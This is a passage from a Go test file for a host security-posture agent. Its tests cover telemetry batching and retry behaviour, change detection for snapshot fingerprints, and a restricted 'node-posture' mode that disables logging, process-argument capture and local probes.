	cfg.Heartbeat = time.Hour
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	trigger := make(chan os.Signal, 1)
	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithTrigger(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}), trigger)
	}()
	var stopOnce sync.Once
	var exitCode int
	stop := func() int {
		stopOnce.Do(func() {
			cancel()
			exitCode = <-done
		})
		return exitCode
	}
	defer func() { _ = stop() }()

	waitSnap := func(what string) SnapshotRequest {
		t.Helper()
		select {
		case req := <-snaps:
			return req
		case <-time.After(2 * time.Second):
			t.Fatalf("timed out waiting for %s snapshot", what)
			return SnapshotRequest{}
		}
	}

	if first := waitSnap("initial"); first.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("initial snapshot mode = %q, want full", first.SnapshotMode)
	}
	select {
	case req := <-snaps:
		t.Fatalf("unexpected snapshot before trigger: mode=%q", req.SnapshotMode)
	case <-time.After(100 * time.Millisecond):
	}

	trigger <- os.Interrupt
	if second := waitSnap("triggered"); second.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("triggered snapshot mode = %q, want full", second.SnapshotMode)
	}
	if code := stop(); code != 0 {
		t.Fatalf("runDaemonWithTrigger exit = %d, want 0", code)
	}
}

func TestTelemetryBatchingAndAdaptive413AndDrops(t *testing.T) {
	origBytes, origEvents := maxTelemetryBatchBytes, maxTelemetryBatchEvents
	maxTelemetryBatchBytes = 640
	maxTelemetryBatchEvents = 3
	t.Cleanup(func() {
		maxTelemetryBatchBytes = origBytes
		maxTelemetryBatchEvents = origEvents
	})

	t.Run("byte and count partitioning with utf8 safe shrink", func(t *testing.T) {
		var dropped atomic.Int64
		bigUTF8 := strings.Repeat("語", 300)
		events := []models.SecurityLogEvent{
			{ID: "l1", Message: "a"},
			{ID: "l2", Message: "b"},
			{ID: "l3", Message: "c"},
			{ID: "l4", Message: "d"},
			{ID: "l5", Message: bigUTF8, Fields: map[string]string{"k": strings.Repeat("v", 200)}},
			{ID: strings.Repeat("x", 600), Message: "unshrinkable-id"},
		}
		batches := partitionTelemetryBatches(context.Background(), events, func(e *models.SecurityLogEvent) bool {
			if len(e.Fields) > 0 {
				e.Fields = nil
				return true
			}
			return shortenTelemetry(&e.Message, &e.Actor, &e.Process, &e.Category, &e.Source)
		}, func(n int64) { dropped.Add(n) })

		if dropped.Load() != 1 {
			t.Fatalf("dropped = %d, want 1", dropped.Load())
		}
		total := 0
		for _, batch := range batches {
			if len(batch) > maxTelemetryBatchEvents {
				t.Fatalf("batch count = %d > %d", len(batch), maxTelemetryBatchEvents)
			}
			raw, err := json.Marshal(rawTelemetry(batch))
			if err != nil {
				t.Fatalf("marshal batch: %v", err)
			}
			if len(raw) > maxTelemetryBatchBytes {
				t.Fatalf("batch bytes = %d > %d", len(raw), maxTelemetryBatchBytes)
			}
			for _, encoded := range batch {
				ev := encoded.value
				if !utf8.ValidString(ev.Message) {
					t.Fatalf("truncated message is invalid UTF-8: %q", ev.Message)
				}
				total++
			}
		}
		if total != 5 {
			t.Fatalf("total kept events = %d, want 5", total)
		}
	})

	t.Run("413 bisect single-event drop and 400 permanent drop", func(t *testing.T) {
		var delivered []string
		var dropped int64
		batches := [][]models.RuntimeEvent{
			{{Comm: "ok1"}, {Comm: "poison413"}, {Comm: "ok2"}},
			{{Comm: "bad400"}},
		}
		rem, err := shipTelemetry(context.Background(), batches, func(batch []models.RuntimeEvent) error {
			if len(batch) > 1 {
				return &apiStatusError{StatusCode: http.StatusRequestEntityTooLarge, Body: "too large"}
			}
			switch batch[0].Comm {
			case "poison413":
				return &apiStatusError{StatusCode: http.StatusRequestEntityTooLarge, Body: "still too large"}
			case "bad400":
				return &apiStatusError{StatusCode: http.StatusBadRequest, Body: "bad"}
			default:
				delivered = append(delivered, batch[0].Comm)
				return nil
			}
		}, func(n int64) { dropped += n })
		if err != nil || len(rem) != 0 {
			t.Fatalf("shipTelemetry = (%v, %v), want nil", rem, err)
		}
		if dropped != 2 || strings.Join(delivered, ",") != "ok1,ok2" {
			t.Fatalf("delivered=%v dropped=%d, want [ok1 ok2] and 2", delivered, dropped)
		}
	})

	t.Run("partial 500 requeues only unsent runtime batches", func(t *testing.T) {
		origSleep := retrySleepFn
		t.Cleanup(func() { retrySleepFn = origSleep })
		var sleeps []time.Duration
		retrySleepFn = func(ctx context.Context, d time.Duration) error {
			if err := ctx.Err(); err != nil {
				return err
			}
			sleeps = append(sleeps, d)
			return nil
		}

		var batchNum atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if batchNum.Add(1) == 1 {
				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: 3})
				return
			}
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte(`{"error":"boom"}`))
		}))
		defer srv.Close()

		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 20})
		for i := 1; i <= 5; i++ {
			sensor.Enqueue(models.RuntimeEvent{PID: uint32(i), Comm: "proc"})
		}
		client := NewClient(srv.URL, "secret-token", false)
		if err := shipRuntimeEvents(context.Background(), sensor, client); err == nil {
			t.Fatal("expected error when batch 2 returns 500")
		}
		requeued := sensor.DrainEvents()
		if len(requeued) != 2 || requeued[0].PID != 4 || requeued[1].PID != 5 {
			t.Fatalf("requeued = %+v, want only unsent PIDs 4 and 5", requeued)
		}
		if st := sensor.Status(); st.DeliveryDropped != 0 {
			t.Fatalf("transient 500 must not increment DeliveryDropped: %+v", st)
		}
		if got := batchNum.Load(); got != 6 {
			t.Fatalf("HTTP batch requests = %d, want 6", got)
		}
		if len(sleeps) != 4 {
			t.Fatalf("retry sleeps = %v, want 4", sleeps)
		}
		if sleeps[0] < 500*time.Millisecond || sleeps[0] >= 1500*time.Millisecond {
			t.Fatalf("first retry sleep = %s, want within [500ms, 1.5s)", sleeps[0])
		}
		if sleeps[1] < time.Second || sleeps[1] >= 3*time.Second {
			t.Fatalf("second retry sleep = %s, want within [1s, 3s)", sleeps[1])
		}
	})
}

func TestFastSnapshotFingerprintAndSuppression(t *testing.T) {
	t.Run("ignores volatile fields without mutating facts", func(t *testing.T) {
		now := time.Now().UTC()
		sensorA := &models.RuntimeSensorStatus{Active: true, UpdatedAt: now, EventsCaptured: 10, EventsDropped: 1, DeliveryDropped: 2, EventsRateLimited: 3}
		a := models.SnapshotFacts{
			SnapshotMode: models.SnapshotModeFast,
			Host:         models.HostMetadata{Hostname: "web-1", UptimeSeconds: 100},
			Ports:        []models.ListeningSocket{{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22}},
			Collectors:   []models.CollectorStatus{{Name: "ports", OK: true, DurationMs: 12}},
			CollectorReports: map[string]models.CollectorReport{
				"ports": {Status: models.CollectorStatusComplete, CollectedAt: now, Authoritative: true},
			},
			RuntimeSensor: sensorA,
		}
		sensorB := &models.RuntimeSensorStatus{Active: true, UpdatedAt: now.Add(time.Minute), EventsCaptured: 99, EventsDropped: 5, DeliveryDropped: 7, EventsRateLimited: 9}
		b := models.SnapshotFacts{
			SnapshotMode: models.SnapshotModeFast,
			Host:         models.HostMetadata{Hostname: "web-1", UptimeSeconds: 160},
			Ports:        []models.ListeningSocket{{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22}},
			Collectors:   []models.CollectorStatus{{Name: "ports", OK: true, DurationMs: 45}},
			CollectorReports: map[string]models.CollectorReport{
				"ports": {Status: models.CollectorStatusComplete, CollectedAt: now.Add(time.Minute), Authoritative: true},
			},
			RuntimeSensor: sensorB,
		}
		tags := map[string]string{"env": "prod"}
		ha := fastSnapshotFingerprint(a, tags)
		hb := fastSnapshotFingerprint(b, tags)
		if ha == "" || ha != hb {
			t.Fatalf("volatile fields changed hash: %q vs %q", ha, hb)
		}
		if a.Host.UptimeSeconds != 100 || a.Collectors[0].DurationMs != 12 || a.RuntimeSensor.EventsCaptured != 10 || a.RuntimeSensor.EventsRateLimited != 3 {
			t.Fatalf("fastSnapshotFingerprint mutated input facts: %+v", a)
		}
		b.Ports = append(b.Ports, models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 8080})
		if hc := fastSnapshotFingerprint(b, tags); hc == ha {
			t.Fatal("port change must change fastSnapshotFingerprint")
		}
	})

	t.Run("suppresses unchanged fast ticks and uploads on change or ceiling", func(t *testing.T) {
		origCollect := collectFactsFn
		origCeiling := unchangedSnapshotCeiling
		unchangedSnapshotCeiling = 160 * time.Millisecond
		defer func() {
			collectFactsFn = origCollect
			unchangedSnapshotCeiling = origCeiling
		}()

		var collectCount atomic.Int32
		var port8080 atomic.Bool
		collect5 := make(chan struct{})
		var collect5Once sync.Once
		collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
			n := collectCount.Add(1)
			if n >= 5 {
				collect5Once.Do(func() { close(collect5) })
			}
			ports := []models.ListeningSocket{{Protocol: "tcp", BindAddress: "127.0.0.1", Port: 22}}
			if port8080.Load() {
				ports = append(ports, models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 8080})
			}
			return models.SnapshotFacts{
				SnapshotMode: mode,
				Host:         models.HostMetadata{Hostname: "web-1", UptimeSeconds: int64(n * 10)},
				Ports:        ports,
			}
		}

		var uploads atomic.Int32
		uploadCh := make(chan int32, 64)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			switch r.URL.Path {
			case snapshotPath:
				n := uploads.Add(1)
				select {
				case uploadCh <- n:
				default:
				}
				_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
			case "/api/v1/ingest/heartbeat":
				_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
			default:
				http.NotFound(w, r)
			}
		}))
		defer srv.Close()

		ctx, cancel := context.WithCancel(context.Background())
		cfg := config.DefaultAgentConfig()
		cfg.ServerURL = srv.URL
		cfg.AgentToken = "agent-tok"
		cfg.Interval = 20 * time.Millisecond
		cfg.InventoryInterval = time.Hour
		cfg.Heartbeat = time.Hour
		cfg.LogsEnabled = false
		cfg.EBPFEnabled = false

		done := make(chan int, 1)
		go func() {
			done <- runDaemonWithClient(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}))
		}()

		waitUploads := func(want int32) bool {
			timer := time.NewTimer(2 * time.Second)
			defer timer.Stop()
			for uploads.Load() < want {
				select {
				case <-uploadCh:
				case <-timer.C:
					return false
				}
			}
			return true
		}
		select {
		case <-collect5:
		case <-time.After(2 * time.Second):
			cancel()
			<-done
			t.Fatalf("timed out waiting for 5 collects, got %d", collectCount.Load())
		}
		// Startup full scan + first fast baseline = 2 uploads; subsequent unchanged fast ticks must be suppressed.
		if got := uploads.Load(); got != 2 {
			cancel()
			<-done
			t.Fatalf("after %d collects, uploads = %d, want 2", collectCount.Load(), got)
		}

		port8080.Store(true)
		if !waitUploads(3) {
			cancel()
			<-done
			t.Fatalf("fact change did not trigger immediate upload: uploads=%d", uploads.Load())
		}

		// Wait past unchangedSnapshotCeiling to verify periodic refresh still uploads.
		beforeCeiling := uploads.Load()
		if !waitUploads(beforeCeiling + 1) {
			cancel()
			<-done
			t.Fatalf("ceiling did not trigger periodic refresh: uploads remained %d", beforeCeiling)
		}
		cancel()
		<-done
		if uploads.Load() <= beforeCeiling {
			t.Fatalf("ceiling did not trigger periodic refresh: uploads remained %d", beforeCeiling)
		}
	})
}

func TestFastSnapshotFingerprintIgnoresTimestampsKeepsEvidenceEpoch(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 12, 22, 10, 0, 0, 0, time.UTC)
	a := models.SnapshotFacts{
		SnapshotMode:  models.SnapshotModeFast,
		Host:          models.HostMetadata{Hostname: "node-1"},
		EvidenceEpoch: "epoch-1",
		CollectorReports: map[string]models.CollectorReport{
			"ports": {
				Status:        models.CollectorStatusComplete,
				StartedAt:     now,
				CollectedAt:   now.Add(time.Second),
				Authoritative: true,
			},
		},
	}
	b := models.SnapshotFacts{
		SnapshotMode:  models.SnapshotModeFast,
		Host:          models.HostMetadata{Hostname: "node-1"},
		EvidenceEpoch: "epoch-1",
		CollectorReports: map[string]models.CollectorReport{
			"ports": {
				Status:        models.CollectorStatusComplete,
				StartedAt:     now.Add(2 * time.Hour),
				CollectedAt:   now.Add(2*time.Hour + time.Minute),
				Authoritative: true,
			},
		},
	}
	ha := fastSnapshotFingerprint(a, nil)
	hb := fastSnapshotFingerprint(b, nil)
	if ha == "" || ha != hb {
		t.Fatalf("StartedAt/CollectedAt changed fingerprint: %q vs %q", ha, hb)
	}
	if a.CollectorReports["ports"].StartedAt != now || a.CollectorReports["ports"].CollectedAt != now.Add(time.Second) {
		t.Fatalf("fastSnapshotFingerprint mutated timestamps: %+v", a.CollectorReports["ports"])
	}

	b.EvidenceEpoch = "epoch-2"
	if hc := fastSnapshotFingerprint(b, nil); hc == ha {
		t.Fatal("new EvidenceEpoch must change fastSnapshotFingerprint")
	}
	b.EvidenceEpoch = ""
	if hd := fastSnapshotFingerprint(b, nil); hd == ha {
		t.Fatal("empty EvidenceEpoch must not match non-empty epoch fingerprint")
	}
}

func TestRunDaemonHeartbeatEvidenceEpochForcesFullUpload(t *testing.T) {
	origCollect := collectFactsFn
	t.Cleanup(func() { collectFactsFn = origCollect })

	var servedEpoch atomic.Value
	servedEpoch.Store("epoch-1")
	var sawContextEpoch atomic.Bool
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		if evidenceEpochFromContext(ctx) != "" {
			sawContextEpoch.Store(true)
		}
		// Return a stale/poison epoch to prove the scan fences facts.EvidenceEpoch from the pre-collection capture.
		return models.SnapshotFacts{
			SnapshotMode:  mode,
			Host:          models.HostMetadata{Hostname: "node-1"},
			EvidenceEpoch: "stale-returned",
		}
	}

	snaps := make(chan SnapshotRequest, 64)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case snapshotPath:
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				t.Errorf("gzip.NewReader: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			raw, err := io.ReadAll(zr)
			_ = zr.Close()
			if err != nil {
				t.Errorf("read snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			var req SnapshotRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode snapshot: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			snaps <- req
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_epoch", PostureScore: 100})
		case "/api/v1/ingest/heartbeat":
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true, EvidenceEpoch: servedEpoch.Load().(string)})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Heartbeat = 20 * time.Millisecond
	cfg.Interval = 25 * time.Millisecond
	cfg.InventoryInterval = 24 * time.Hour
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	trigger := make(chan os.Signal, 1)
	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithTrigger(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}), trigger)
	}()
	defer func() {
		cancel()
		<-done
	}()

	waitEpochSnap := func(epoch string) SnapshotRequest {
		t.Helper()
		timer := time.NewTimer(3 * time.Second)
		defer timer.Stop()
		for {
			select {
			case req := <-snaps:
				if req.Facts.EvidenceEpoch == epoch {
					return req
				}
			case <-timer.C:
				t.Fatalf("timed out waiting for snapshot epoch %q", epoch)
			}
		}
	}

	first := waitEpochSnap("epoch-1")
	if first.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("new epoch snapshot mode = %q, want full", first.SnapshotMode)
	}
	if first.Facts.CollectorReports != nil && first.Facts.CollectionMode == models.CollectionModeNodePosture {
		t.Fatalf("unexpected node posture mode for standard run: %+v", first.Facts)
	}
	if !sawContextEpoch.Load() {
		t.Fatal("collector did not receive pre-collection evidence epoch in context")
	}

	// Same epoch must not force another full upload.
	deadline := time.Now().Add(120 * time.Millisecond)
	for time.Now().Before(deadline) {
		select {
		case req := <-snaps:
			if req.Facts.EvidenceEpoch == "epoch-1" && req.SnapshotMode == models.SnapshotModeFull {
				t.Fatalf("duplicate full upload for unchanged epoch-1: %+v", req)
			}
		case <-time.After(10 * time.Millisecond):
		}
	}

	servedEpoch.Store("epoch-2")
	second := waitEpochSnap("epoch-2")
	if second.SnapshotMode != models.SnapshotModeFull {
		t.Fatalf("second epoch snapshot mode = %q, want full", second.SnapshotMode)
	}
}

func TestRunFlagsNodePostureDisablesProbes(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	err := fs.Parse([]string{
		"--node-posture",
		"--node-name", "edge-01",
		"--host-root", "/host",
		"--podman-socket", "/run/podman/podman.sock",
		"--enable-logs",
		"--retain-process-args",
		"--fim-paths", "/etc/passwd",
		"--tls-paths", "/etc/ssl/cert.pem",
		"--tls-endpoints", "example.com:443",
	})
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.FIMPaths = []string{"/etc/from-config"}
	cfg.TLSPaths = []string{"/etc/from-config.pem"}
	cfg.TLSEndpoints = []string{"from-config:443"}
	rv.apply(fs, &cfg)
	if !cfg.NodePosture || cfg.NodeName != "edge-01" || cfg.HostRoot != "/host" || cfg.PodmanSocket != "/run/podman/podman.sock" {
		t.Fatalf("node posture flags not applied: %+v", cfg)
	}
	if cfg.LogsEnabled || cfg.RetainProcessArgs {
		t.Fatalf("node posture must disable logs and process args: %+v", cfg)
	}
	if cfg.FIMPaths != nil || cfg.TLSPaths != nil || cfg.TLSEndpoints != nil {
		t.Fatalf("node posture must clear FIM/TLS probes: fim=%v tls=%v endpoints=%v", cfg.FIMPaths, cfg.TLSPaths, cfg.TLSEndpoints)
	}

	scanFs, sv := newScanFlagSet()
	if err := scanFs.Parse([]string{
		"--node-posture",
		"--node-name", "edge-02",
		"--host-root", "/host2",
		"--podman-socket", "/run/podman2.sock",
	}); err != nil {
		t.Fatalf("parse scan: %v", err)
	}
	if !*sv.nodePosture || *sv.nodeName != "edge-02" || *sv.hostRoot != "/host2" || *sv.podmanSocket != "/run/podman2.sock" {
		t.Fatalf("scan node posture flag values wrong: posture=%v name=%q root=%q sock=%q", *sv.nodePosture, *sv.nodeName, *sv.hostRoot, *sv.podmanSocket)
	}
}

func TestNodePostureValidationRequiresNodeNameAndValidHostRoot(t *testing.T) {
	t.Setenv("VULNFROG_NODE_NAME", "")
	t.Setenv("VULNFROG_HOST_ROOT", "")
	t.Setenv("VULNFROG_NODE_POSTURE", "")
	t.Setenv("VULNFROG_AGENT_TOKEN", "")

	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"scan", "--node-posture", "--host-root", "/host"})
	})
	if code != 2 || !strings.Contains(stderr, "--node-name") {
		t.Fatalf("missing node-name exit=%d stderr=%q, want exit 2 and --node-name", code, stderr)
	}

	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"scan", "--node-posture", "--node-name", "edge-01", "--host-root", "/"})
	})
	if code != 2 || !strings.Contains(stderr, "--host-root") {
		t.Fatalf("root host-root exit=%d stderr=%q, want exit 2 and --host-root", code, stderr)
	}

	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"scan", "--node-posture", "--node-name", "edge-01", "--host-root", ""})
	})
	if code != 2 || !strings.Contains(stderr, "must not be empty") {
		t.Fatalf("empty host-root exit=%d stderr=%q, want exit 2 and empty error", code, stderr)
	}

	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"scan", "--node-posture", "--node-name", "edge-01", "--host-root", "/host/"})
	})
	if code != 2 || !strings.Contains(stderr, "clean path") {
		t.Fatalf("unclean host-root exit=%d stderr=%q, want exit 2 and clean path error", code, stderr)
	}

	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"scan", "--node-posture", "--node-name", "edge-01", "--host-root", "/host"})
	})
	if code != 2 || !strings.Contains(stderr, "provisioned agent token") {
		t.Fatalf("missing credential exit=%d stderr=%q, want exit 2 and provisioned token error", code, stderr)
	}

	cfg := config.DefaultAgentConfig()
	cfg.NodePosture = true
	cfg.NodeName = "edge-01"
	if err := finalizeNodePostureConfig(&cfg, false); err != nil {
		t.Fatalf("unset host root should default: %v", err)
	}
	if cfg.HostRoot != "/host" {
		t.Fatalf("default host root = %q, want /host", cfg.HostRoot)
	}
}

func TestNodePostureEnrollmentDisabledWithoutServerOrCollectHost(t *testing.T) {
	var requests int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&requests, 1)
		w.WriteHeader(http.StatusInternalServerError)
	}))
	defer srv.Close()

	t.Setenv("VULNFROG_NODE_POSTURE", "true")
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"enroll", "--server", srv.URL, "--enroll", "enroll-secret", "--state-file", filepath.Join(t.TempDir(), "agent.token")})
	})
	if code != 2 || !strings.Contains(stderr, "node-posture") {
		t.Fatalf("enroll in node-posture exit=%d stderr=%q, want exit 2", code, stderr)
	}
	if got := atomic.LoadInt32(&requests); got != 0 {
		t.Fatalf("enroll in node-posture made %d server requests, want 0", got)
	}

	cfg := config.DefaultAgentConfig()
	cfg.NodePosture = true
	cfg.NodeName = "edge-01"
	cfg.ServerURL = srv.URL
	cfg.EnrollmentToken = "enroll-secret"
	err := resolveAgentTokenForRun(context.Background(), &cfg, filepath.Join(t.TempDir(), "agent.token"), false)
	if err == nil || !strings.Contains(err.Error(), "node-posture") {
		t.Fatalf("node-posture enrollment resolve err=%v, want fail closed", err)
	}
	if cfg.AgentToken != "" {
		t.Fatalf("node-posture enrollment populated token %q, want empty", cfg.AgentToken)
	}
	if got := atomic.LoadInt32(&requests); got != 0 {
		t.Fatalf("node-posture resolve made %d server requests, want 0", got)
	}
}

func TestRunDaemonNodePostureAvoidsPodUptimeAndLocalPackageDB(t *testing.T) {
	origUptime, origCollect, origPkg := hostUptimeFn, collectFactsFn, packageDBFingerprintFn
	t.Cleanup(func() {
		hostUptimeFn, collectFactsFn, packageDBFingerprintFn = origUptime, origCollect, origPkg
	})

	var uptimeCalls int32
	hostUptimeFn = func() int64 {
		atomic.AddInt32(&uptimeCalls, 1)
		return 12345
	}
	var pkgMu sync.Mutex
	var pkgPaths []string
	var localPkgCalls int32
	packageDBFingerprintFn = func(paths []string) string {
		atomic.AddInt32(&localPkgCalls, 1)
		pkgMu.Lock()
		pkgPaths = append([]string(nil), paths...)
		pkgMu.Unlock()
		return "host-pkg-hash"
	}
	collectCfgCh := make(chan config.AgentConfig, 1)
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		select {
		case collectCfgCh <- cfg:
		default:
		}
		return models.SnapshotFacts{SnapshotMode: mode, CollectionMode: models.CollectionModeNodePosture}
	}

	heartbeats := make(chan HeartbeatRequest, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case snapshotPath:
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_1", PostureScore: 100})
		case "/api/v1/ingest/heartbeat":
			var req HeartbeatRequest
			_ = json.NewDecoder(r.Body).Decode(&req)
			select {
			case heartbeats <- req:
			default:
			}
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	hostRoot := t.TempDir()
	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.NodePosture = true
	cfg.NodeName = "edge-01"
	cfg.HostRoot = hostRoot
	cfg.Heartbeat = 20 * time.Millisecond
	cfg.Interval = time.Hour
	cfg.InventoryInterval = time.Hour
	cfg.LogsEnabled = true
	cfg.RetainProcessArgs = true
	cfg.EBPFEnabled = false

	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithClient(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}))
	}()
	var stopOnce sync.Once
	var exitCode int
	stop := func() int {
		stopOnce.Do(func() {
			cancel()
			exitCode = <-done
		})
		return exitCode
	}
	defer func() { _ = stop() }()

	var hb HeartbeatRequest
	select {
	case hb = <-heartbeats:
	case <-time.After(2 * time.Second):
		stop()
		t.Fatal("heartbeat was not sent")
	}
	var seenCfg config.AgentConfig
	select {
	case seenCfg = <-collectCfgCh:
	case <-time.After(2 * time.Second):
		stop()
		t.Fatal("snapshot collection did not run")
	}
	if code := stop(); code != 0 {
		t.Fatalf("node-posture daemon exit = %d, want 0", code)
	}
	if atomic.LoadInt32(&uptimeCalls) != 0 || hb.UptimeSeconds != 0 {
		t.Fatalf("node-posture read pod uptime: calls=%d heartbeat=%d", atomic.LoadInt32(&uptimeCalls), hb.UptimeSeconds)
	}
	if atomic.LoadInt32(&localPkgCalls) != 0 {
		t.Fatal("node-posture daemon called local package DB fingerprint")
	}
	pkgMu.Lock()
	gotPaths := append([]string(nil), pkgPaths...)
	pkgMu.Unlock()
	if len(gotPaths) != 0 {
		t.Fatalf("node-posture package fingerprint paths = %v, want none", gotPaths)
	}
	if seenCfg.RetainProcessArgs || seenCfg.LogsEnabled || seenCfg.FIMPaths != nil || seenCfg.TLSPaths != nil || seenCfg.TLSEndpoints != nil {
		t.Fatalf("node-posture probe config not disabled: %+v", seenCfg)
	}
}

func TestNodePosturePackageDBFingerprintConfinedToHostRoot(t *testing.T) {
	orig := packageDBFingerprintFn
	t.Cleanup(func() { packageDBFingerprintFn = orig })
	localCalled := false
	packageDBFingerprintFn = func([]string) string {
		localCalled = true
		return "local-hash"
	}
	hostRoot := t.TempDir()
	statusPath := filepath.Join(hostRoot, "var", "lib", "dpkg", "status")
	if err := os.MkdirAll(filepath.Dir(statusPath), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(statusPath, []byte("Package: openssl\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.NodePosture = true
	cfg.HostRoot = hostRoot
	got := snapshotPackageDBFingerprint(cfg)
	want := collectors.PackageDBFingerprintInRoot(hostRoot)
	if got == "" || got != want {
		t.Fatalf("node-posture fingerprint = %q, want %q", got, want)
	}
	if localCalled {
		t.Fatal("node-posture fingerprint called local package fingerprint")
	}
}

func TestEBPFSensorOptionsNodePostureDisablesProcAndCanaries(t *testing.T) {
	t.Parallel()
	cfg := config.DefaultAgentConfig()
	cfg.NodePosture = true
	cfg.CanaryPaths = []string{"/etc/vulnfrog/canary"}
	opts := ebpfSensorOptions(true, cfg)
	if !opts.Enabled || opts.ProcRoot != "/dev/null" || len(opts.CanaryPaths) != 0 {
		t.Fatalf("node-posture sensor opts = %+v", opts)
	}
	cfg.NodePosture = false
	opts = ebpfSensorOptions(true, cfg)
	if opts.ProcRoot != "" || len(opts.CanaryPaths) != 1 {
		t.Fatalf("standard sensor opts = %+v", opts)
	}
}

func TestShipRuntimeEventsNodePostureStripsProcessArgs(t *testing.T) {
	t.Parallel()
	events := testRuntimeEvents()
	if events[0].Args == "" {
		t.Fatal("fixture missing args")
	}
	var sent RuntimeRequest
	var mu sync.Mutex
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		zr, err := gzip.NewReader(r.Body)
		if err != nil {
			t.Errorf("gzip.NewReader: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		defer zr.Close()
		raw, err := io.ReadAll(zr)
		if err != nil {
			t.Errorf("read body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		var req RuntimeRequest
		if err := json.Unmarshal(raw, &req); err != nil {
			t.Errorf("decode body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		mu.Lock()
		sent = req
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
	}))
	defer srv.Close()

	client := NewClient(srv.URL, "secret-token", false)
	sensor := ebpf.NewSensor(ebpf.SensorOptions{})
	for _, evt := range events {
		sensor.Enqueue(evt)
	}
	if err := shipRuntimeEvents(context.Background(), sensor, client, true); err != nil {
		t.Fatalf("shipRuntimeEvents() error = %v", err)
	}
	mu.Lock()
	got := sent
	mu.Unlock()
	if len(got.Events) != len(events) {
		t.Fatalf("events = %d, want %d", len(got.Events), len(events))
	}
	for i, evt := range got.Events {
		if evt.Args != "" {
			t.Fatalf("event %d args = %q, want stripped", i, evt.Args)
		}
	}
}

func TestResolveAgentTokenForRunNodePostureFailsClosed(t *testing.T) {
	t.Parallel()
	stateFile := filepath.Join(t.TempDir(), "agent.token")
	if err := savePendingPairing(pendingPairingPath(stateFile), PendingPairing{
		PairingID:  "pair-1",
		PollSecret: "secret",
		ServerURL:  "http://127.0.0.1:1",
		ExpiresAt:  time.Now().UTC().Add(time.Hour),
	}); err != nil {
		t.Fatalf("savePendingPairing: %v", err)
	}
